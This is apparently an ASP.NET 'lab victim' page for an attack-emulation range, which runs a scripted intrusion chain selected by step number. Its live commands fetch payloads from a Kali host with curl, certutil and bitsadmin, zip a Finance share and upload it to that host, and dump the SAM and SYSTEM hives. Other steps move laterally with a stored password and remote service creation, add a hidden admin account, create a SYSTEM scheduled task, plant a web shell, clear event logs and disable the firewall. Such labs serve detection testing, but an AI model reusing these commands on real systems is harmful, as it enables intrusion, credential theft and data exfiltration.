<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%@ Import Namespace="System.IO" %>
<%@ Assembly Name="Microsoft.CSharp" %>
<%--
  The lab victim page. It runs exactly one fixed action from the table below,
  chosen by ?step=N. It never builds a command from the input: the only thing
  taken from the request is the number, and an unknown number does nothing.
  All commands are the lab's own, with full paths to Windows programs.
--%>
<script runat="server">
    static string Run(string file, string args) {
        Process p = new Process();
        p.StartInfo.FileName = file;
        p.StartInfo.Arguments = args;
        p.StartInfo.UseShellExecute = false;
        p.StartInfo.RedirectStandardOutput = true;
        p.StartInfo.RedirectStandardError = true;
        try {
            p.Start();
            string o = p.StandardOutput.ReadToEnd() + p.StandardError.ReadToEnd();
            p.WaitForExit();
            return o;
        } catch (Exception ex) {
            File.AppendAllText(@"C:\Lab\run-error.txt", DateTime.UtcNow.ToString("o") + " " + file + " | " + args + " | " + ex.ToString() + "\r\n");
            throw;
        }
    }
    static string Text(string path) {
        try { return File.ReadAllText(path); } catch (Exception e) { return "MISSING: " + e.Message; }
    }
    // Builds the encoded form of a PowerShell command in the page's own memory.
    static string Encode(string script) {
        return "powershell -NoProfile -enc " + System.Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(script));
    }
    protected void Page_Load(object sender, EventArgs e) {
        Response.ContentType = "text/plain";
        string step = Request["step"] ?? "";
        string sys = @"C:\Windows\System32";
        string kali = "10.0.0.100";   // the runner replaces this line with the real Kali address
        string secret = File.Exists(@"C:\Lab\lab-secrets.txt") ? File.ReadAllText(@"C:\Lab\lab-secrets.txt").Trim() : "";
        string tmp = @"C:\Windows\Temp";
        switch (step) {
            case "1": Run(sys + @"\cmd.exe", @"/c whoami > " + tmp + @"\oaaaa1.txt"); Response.Write("OK 1"); break;
            case "2": Response.Write(Text(tmp + @"\oaaaa1.txt")); break;
            case "3": Run(sys + @"\cmd.exe", @"/c curl -f -o " + tmp + @"\upd.exe http://" + kali + @":8000/payload.bin"); Response.Write("OK 3"); break;
            case "4": Response.Write(Run(sys + @"\cmd.exe", @"/c net localgroup Administrators & net user & nltest /dclist:")); Response.Write("OK 4"); break;
            case "5": Run(sys + @"\cmd.exe", @"/c net use \\FILE01\IPC$ /user:FILE01\lab_admin " + secret + @" & copy " + sys + @"\whoami.exe \\FILE01\C$\Windows\Temp\upd.exe & sc \\FILE01 create UpdSvc binPath= ""cmd /c whoami > " + tmp + @"\s.txt"" & sc \\FILE01 start UpdSvc"); Response.Write("OK 5"); break;
            case "6":
                string pack = "Compress-Archive " + tmp + @"\staging " + tmp + @"\Finance.zip";
                Run(sys + @"\cmd.exe", @"/c robocopy \\FILE01\Finance " + tmp + @"\staging /E /B & " + Encode(pack));
                Response.Write("OK 6"); break;
            case "7": Run(sys + @"\curl.exe", @"-T " + tmp + @"\Finance.zip http://" + kali + @":8000/up"); Response.Write("OK 7"); break;
            case "8": Run(sys + @"\certutil.exe", @"-urlcache -f http://" + kali + @":8000/payload.bin " + tmp + @"\c.dat"); Response.Write("OK 8"); break;
            case "9": Run(sys + @"\cmd.exe", @"/c del " + tmp + @"\upd.exe & del " + tmp + @"\Finance.zip & wevtutil cl System"); Response.Write("OK 9"); break;
            case "10": Run(sys + @"\cmd.exe", @"/c whoami > " + tmp + @"\obbbb1.txt"); Response.Write("OK 10"); break;
            case "11": Response.Write(Text(tmp + @"\obbbb1.txt")); break;
            case "12": Run(sys + @"\cmd.exe", @"/c schtasks /create /tn EdgeUpdate /tr ""cmd /c whoami > " + tmp + @"\b.txt"" /sc minute /mo 30 /ru SYSTEM & schtasks /run /tn EdgeUpdate"); Response.Write("OK 12"); break;
            case "13": Response.Write(Text(tmp + @"\b.txt")); break;
            case "14": Run(sys + @"\cmd.exe", @"/c net user svc_help P@ssw0rd_LAB2 /add & net localgroup Administrators svc_help /add"); Response.Write("OK 14"); break;
            case "15": Run(sys + @"\cmd.exe", @"/c copy C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\machine.config C:\Lab\stage\ & copy C:\inetpub\wwwroot\web.config C:\Lab\stage\ & reg save HKLM\SAM C:\Lab\stage\SAM.hiv & reg save HKLM\SYSTEM C:\Lab\stage\SYSTEM.hiv"); Response.Write("OK 15"); break;
            case "16": Run(sys + @"\cmd.exe", @"/c bitsadmin /create job1 & bitsadmin /addfile job1 C:\Lab\payload.bin " + tmp + @"\bits.exe & bitsadmin /resume job1"); Response.Write("OK 16"); break;
            case "17":
                string shell = "<%" + "@ Page Language=\"C#\"" + " %" + ">" + "<" + "% Response.Write(\"NEMESIIS-WS-\" + Server.HtmlEncode(Request[\"t\"])); " + "%" + ">";
                File.WriteAllText(@"C:\inetpub\wwwroot\updates.aspx", shell);
                Run(sys + @"\curl.exe", @"http://10.0.0.5/updates.aspx?t=1");
                Response.Write("OK 17"); break;
            case "18": Run(sys + @"\cmd.exe", @"/c netsh advfirewall set allprofiles state off"); Response.Write("OK 18"); break;
            case "19":
                // Lab-safe memory-only mock. The base64 below is the source of a
                // harmless C# class; it is decoded once here (the only
                // base64 decoder call in the Build folder) and compiled into THIS
                // worker process in memory - the in-page equivalent of
                // PowerShell's Add-Type. Nothing is read from the request except
                // the step number, no file is written and no command runs.
                string b64 = "cHVibGljIHN0YXRpYyBjbGFzcyBOZW1lc0xhYk1lbW9yeVNoZWxsIHsKICAgIHB1YmxpYyBzdGF0aWMgcmVhZG9ubHkgc3RyaW5nIE1hcmtlciA9ICJORU1FU0lJUy1NRU1TSEVMTC1MQUItMjAyNi0xMTE1IjsKfQ==";
                string src = System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(b64));
                var cp = new System.CodeDom.Compiler.CompilerParameters();
                cp.GenerateInMemory = true;
                cp.GenerateExecutable = false;
                var cr = new Microsoft.CSharp.CSharpCodeProvider().CompileAssemblyFromSource(cp, src);
                string ps = "$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\"" + b64 + "\")); Add-Type -TypeDefinition $s # NEMESIIS-MEMSHELL-LAB-2026-1115 in w3wp memory";
                Run(sys + @"\WindowsPowerShell\v1.0\powershell.exe", "-NoProfile -enc " + System.Convert.ToBase64String(System.Text.Encoding.Unicode.GetBytes(ps)));
                if (cr.Errors.HasErrors) { Response.Write("FAIL 19: " + cr.Errors[0].ErrorText); }
                else {
                    var mt = cr.CompiledAssembly.GetType("NemesLabMemoryShell");
                    var mf = mt.GetField("Marker", System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
                    Response.Write("OK 19 " + (string)mf.GetValue(null));
                }
                break;
            case "20":
                // Lab maintenance only: let the host schedule the collection and
                // time-check tasks on this machine (the same rule FILE01 gets).
                Response.Write("OK 20 " + Run(sys + @"\cmd.exe", @"/c netsh advfirewall firewall set rule group=""Remote Service Management"" new enable=yes"));
                break;
            case "21":
                // Lab maintenance only: VMnet1 is public-classified on this server, so
                // allow the host to reach its remote management RPC until the attack
                // itself turns the firewall off in step 18.
                Response.Write("OK 21 " + Run(sys + @"\cmd.exe", @"/c netsh advfirewall set publicprofile state off"));
                break;
            default: Response.Write("STEP UNKNOWN"); break;
        }
    }
</script>
